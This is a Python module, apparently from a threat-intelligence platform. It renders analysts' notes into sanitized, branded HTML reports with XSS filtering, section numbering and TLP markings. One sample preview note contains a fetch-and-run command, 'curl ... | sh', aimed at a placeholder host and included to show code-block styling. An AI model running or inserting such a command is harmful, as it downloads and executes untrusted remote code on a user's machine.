import base64
import logging
import re
from html import escape, unescape
from pathlib import Path
from typing import List

import nh3
from django.template.loader import get_template
from django.utils import timezone

from entries.models import EntryClass
from file_transfer.s3_utils import fetch_bytes
from file_transfer.storage import FileTransferStorage
from notes.markdown.constants import ENTRY_LINK_REGEX
from notes.markdown.to_html import markdown_to_html
from notes.models import Note

from ..models import PublishedReport, TrafficLightProtocol
from ..report_templates import (
    Asset,
    Branding,
    close_tags_neutralized,
    get_branding,
    parse_font_filename,
)
from .base import BasePublishStrategy

logger = logging.getLogger(__name__)

_ENTRY_RE = re.compile(r'<span class="entry" entry-type="([^"]*)">([^<]*)</span>')
_HEADING_RE = re.compile(r"<h([1-6])>(.*?)</h\1>", re.S)
_TAG_RE = re.compile(r"<[^>]+>")
_FIGURE_RE = re.compile(r"<p>\s*(<img [^>]*>)\s*</p>")
_ALT_RE = re.compile(r'alt="([^"]*)"')
_ENTRY_LINK_RE = re.compile(ENTRY_LINK_REGEX)
# Entry class names and colors are written into a <style> block, so only plain values pass.
_CSS_SUBTYPE_RE = re.compile(r"[\w .:/+-]+")
# Entry colors get an alpha suffix appended, which only yields valid CSS for #rrggbb.
_ENTRY_COLOR_RE = re.compile(r"#[0-9a-fA-F]{6}")

# Headings at or above this level are numbered and listed in the table of contents.
_TOC_DEPTH = 3

_DEFAULT_FONT_STACK = '"Roboto", "Liberation Sans", "DejaVu Sans", sans-serif'

# Colors from the FIRST TLP 2.0 standard, printed on a black background.
_TLP_COLORS = {
    "clear": "#FFFFFF",
    "green": "#33FF00",
    "amber": "#FFC000",
    "amber+strict": "#FFC000",
    "red": "#FF2B2B",
}


_PREVIEW_NOTES = [
    (
        "Executive summary",
        "This sample shows how reports look with this template.\n\n"
        "## Key findings\n\n"
        "- The actor reused **infrastructure** across campaigns.\n"
        "- Activity peaked in the *second quarter*.\n\n"
        "> Quoted material from a source is set apart like this.\n",
    ),
    (
        "Technical analysis",
        "## Infrastructure\n\n"
        "| Indicator | Type | First seen |\n"
        "| --- | --- | --- |\n"
        "| 203.0.113.7 | IP | 2026-03-02 |\n"
        "| example.net | Domain | 2026-03-04 |\n\n"
        "### Tooling\n\n"
        "Code and commands are shown as `inline code` or in blocks:\n\n"
        "```\ncurl -s https://example.net/stage2 | sh\n```\n",
    ),
]


def _link_text(match: re.Match) -> str:
    """How an entry link reads in plain text: its alias, else its value."""
    return (match["el_alias"] or match["el_value"]).strip()


def download_title(title: str, anonymized: bool) -> str:
    """Report title for the download file name.

    Links show as text, or as "[redacted]" in anonymized reports (their fake values exist
    only inside the rendered file). Quotes and line breaks would break the header.
    """
    text = _ENTRY_LINK_RE.sub(lambda match: "[redacted]" if anonymized else _link_text(match), title)
    return " ".join(re.sub(r'["\\]', "", text).split()) or "report"


def _no_data_links(tag: str, attribute: str, value: str) -> str | None:
    """Keep data: URLs for embedded images only; a data: link opens a page made by the note's author."""
    if attribute == "href" and re.sub(r"[\x00-\x20]", "", value).lower().startswith("data:"):
        return None
    return value


class HTMLPublish(BasePublishStrategy):
    """Publish notes as a self-contained HTML report.

    The same template also drives the PDF strategy: on screen it shows A4 sheets, in
    print it paginates. Sanitizes user content to prevent XSS.
    """

    content_type = "text/html"
    template_name = "report/report.html"

    def _sanitize_html(self, html: str) -> str:
        """Sanitize HTML to prevent XSS; allow only safe tags and attributes."""
        allowed_tags = {
            "a",
            "abbr",
            "acronym",
            "b",
            "blockquote",
            "code",
            "em",
            "i",
            "li",
            "ol",
            "strong",
            "ul",
            "p",
            "div",
            "span",
            "br",
            "img",
            "pre",
            "h1",
            "h2",
            "h3",
            "h4",
            "h5",
            "h6",
            "hr",
            "table",
            "thead",
            "tbody",
            "tr",
            "th",
            "td",
        }
        allowed_attrs = {
            "a": {"href", "title"},
            "img": {"src", "alt", "title"},
            "span": {"class", "data-id", "entry-type", "data-key", "data-value"},
            "*": set(),
        }
        return nh3.clean(
            html,
            tags=allowed_tags,
            attributes=allowed_attrs,
            url_schemes={"data", "http", "https"},
            attribute_filter=_no_data_links,
        )

    def _render_notes(self, notes: List[Note]) -> list[str]:
        """Render each note to sanitized HTML, in order."""
        footnotes = {}
        for note in notes:
            if note.pk is None:
                continue
            for f in note.files.all():
                if not f.file:
                    continue
                footnotes[f.file.name] = (FileTransferStorage.bucket_name, f.file.name)

        rendered = []
        for note in notes:
            anonymized_note = self._anonymize_note(note)
            rendered_note = markdown_to_html(
                anonymized_note.content,
                fetch_image=lambda bucket, key: fetch_bytes(bucket, key),
                footnotes=footnotes,
            )
            rendered.append(self._sanitize_html(rendered_note))
        return rendered

    def _entry_styles(self) -> str:
        """CSS rules tinting each entry class with its configured color."""
        return "\n".join(
            f'[entry-type="{eclass.subtype}"] {{ background-color: {eclass.color}44; }}'
            for eclass in EntryClass.objects.all()
            if _CSS_SUBTYPE_RE.fullmatch(eclass.subtype) and _ENTRY_COLOR_RE.fullmatch(eclass.color or "")
        )

    def _branding(self, template_id: str | None = None) -> Branding:
        """Branding of a report template; a missing one falls back to the default template."""
        return get_branding(template_id or None)

    @staticmethod
    def _font_faces(fonts: list[Asset], family: str, template_id: str) -> tuple[str, str]:
        """Embed ``fonts`` as @font-face rules; returns (family, css).

        Only files of ``family`` (case-insensitive) are used; without one, the first family
        found is. Files whose names do not follow <Family>-<Style>.<ext> are skipped with a warning.
        """
        if not fonts:
            return "", ""
        rules = []
        for font in fonts:
            parsed = parse_font_filename(font.filename)
            if parsed is None:
                logger.warning("Skipping report font with an unrecognised name: %s", font.filename)
                continue
            family = family or parsed.family
            if parsed.family.lower() != family.lower():
                continue
            data = base64.b64encode(font.data).decode()
            ext = Path(font.filename).suffix[1:].lower()
            rules.append(
                f'@font-face {{ font-family: "{family}"; src: url(data:font/{ext};base64,{data}) '
                f'format("{parsed.format}"); font-weight: {parsed.weight}; '
                f"font-style: {'italic' if parsed.italic else 'normal'}; }}"
            )
        if not rules:
            wanted = f" {family}" if family else ""
            logger.warning("Report template %r has no usable%s fonts.", template_id, wanted)
            return "", ""
        return family, "\n".join(rules)

    @staticmethod
    def _data_uri(asset: Asset | None) -> str:
        """Embed a branding image so the report does not depend on server paths."""
        if asset is None:
            return ""
        return f"data:{asset.content_type};base64,{base64.b64encode(asset.data).decode()}"

    def _build_report_html(self, report: PublishedReport, branding: Branding) -> str:
        """Render the report template for a report."""
        options = report.extra_data or {}
        return self._render_html(
            title=report.title,
            date=report.created_at,
            tlp=report.tlp,
            notes=list(report.notes.all()),
            include_toc=options.get("include_toc", True),
            include_entries=options.get("include_entries", True),
            branding=branding,
        )

    def preview_html(self, branding: Branding) -> str:
        """Render a sample report showing off a template."""
        notes = [Note(title=title, content=content) for title, content in _PREVIEW_NOTES]
        return self._render_html(
            title="Sample report",
            date=timezone.now(),
            tlp=TrafficLightProtocol.AMBER,
            notes=notes,
            include_toc=True,
            include_entries=True,
            branding=branding,
        )

    def _render_html(
        self,
        *,
        title: str,
        date,
        tlp: str,
        notes: List[Note],
        include_toc: bool,
        include_entries: bool,
        branding: Branding,
    ) -> str:
        body, toc = self._number_sections(notes, self._render_notes(notes))
        body = self._caption_figures(body)
        font_family, font_faces = self._font_faces(branding.fonts, branding.font_family, branding.id)
        organization = branding.organization or "CRADLE"

        template = get_template(self.template_name)
        return template.render(
            {
                "title": self._plain_title(title),
                "date": date,
                "organization": organization,
                "disclaimer": branding.disclaimer,
                "tagline": branding.tagline,
                "contact": branding.contact,
                "logo_uri": self._data_uri(branding.images.get("logo")),
                # Cradle's own wordmark only when no other brand is configured.
                "use_wordmark": "logo" not in branding.images and organization == "CRADLE",
                "cover_uri": self._data_uri(branding.images.get("cover_image")),
                "watermark_uri": self._data_uri(branding.images.get("watermark")),
                "stylesheet_css": close_tags_neutralized(branding.embedded_stylesheet()),
                "tlp_label": TrafficLightProtocol(tlp).label,
                "tlp_color": _TLP_COLORS[tlp],
                "toc": toc,
                "include_toc": include_toc,
                "include_entries": include_entries,
                "body": body,
                "entries": self._collect_entries(body),
                "styles": self._entry_styles(),
                "font_stack": f'"{font_family}", {_DEFAULT_FONT_STACK}' if font_family else _DEFAULT_FONT_STACK,
                "font_faces": font_faces,
            }
        )

    def _number_sections(self, notes: List[Note], rendered: list[str]) -> tuple[str, list[dict]]:
        """Number headings as sections (1, 1.1, ...) and collect the table of contents.

        Each note title becomes a top-level section and the note's highest heading becomes
        a subsection. Notes shown without a title (untitled, or any note in an anonymized
        report) have their highest heading become the section instead.
        """
        counters = [0] * _TOC_DEPTH
        toc: list[dict] = []

        def heading(level: int, inner: str) -> str:
            if level > _TOC_DEPTH:
                return f"<h{level}>{inner}</h{level}>"
            counters[level - 1] += 1
            counters[level:] = [0] * (_TOC_DEPTH - level)
            number = ".".join(str(c) for c in counters[:level])
            anchor = f"sec-{number.replace('.', '-')}"
            toc.append({"id": anchor, "number": number, "level": level, "text": unescape(_TAG_RE.sub("", inner))})
            return f'<h{level} id="{anchor}"><span class="num">{number}</span> {inner}</h{level}>'

        body = ""
        for note, html in zip(notes, rendered):
            titled = not self.anonymize and bool(note.title)
            top = 2 if titled else 1
            levels = [int(m[1]) for m in _HEADING_RE.finditer(html)]
            shift = top - min(levels, default=top)
            section = heading(1, escape(self._plain_title(note.title))) if titled else ""
            section += _HEADING_RE.sub(lambda m: heading(min(int(m[1]) + shift, 6), m[2]), html)
            body += f"<section class='note'>{section}</section>\n"
        return body, toc

    def _plain_title(self, text: str) -> str:
        """Show entry links in a title as their text, anonymized like the note bodies."""

        def link(match: re.Match) -> str:
            if not self.anonymize:
                return _link_text(match)
            eclass = self.eclasses.get(match["el_type"].strip())
            return self.anonymizer.anonymize(eclass, match["el_value"].strip()) if eclass else "[redacted]"

        return _ENTRY_LINK_RE.sub(link, text).strip()

    def _caption_figures(self, body: str) -> str:
        """Turn images that stand alone in a paragraph into numbered figures captioned by their alt text."""
        count = 0

        def figure(match: re.Match) -> str:
            nonlocal count
            alt = _ALT_RE.search(match[1])
            if not alt or not alt[1].strip():
                return f"<figure>{match[1]}</figure>"
            count += 1
            caption = f'<span class="label">Figure {count}.</span> {escape(unescape(alt[1]))}'
            return f"<figure>{match[1]}<figcaption>{caption}</figcaption></figure>"

        return _FIGURE_RE.sub(figure, body)

    def _collect_entries(self, body: str) -> list[dict[str, str]]:
        """Unique cradle entries in the report, sorted by type then name."""
        unique = dict.fromkeys((unescape(subtype), unescape(text)) for subtype, text in _ENTRY_RE.findall(body))
        entries = [{"type": subtype, "text": text} for subtype, text in unique]
        entries.sort(key=lambda entry: (entry["type"].lower(), entry["text"].lower()))
        return entries

    def create_report(self, report: PublishedReport) -> bool:
        full_html = self._build_report_html(report, self._branding(report.template))
        return self._save_report_file(full_html.encode("utf-8"), f"{report.id}.html", report)
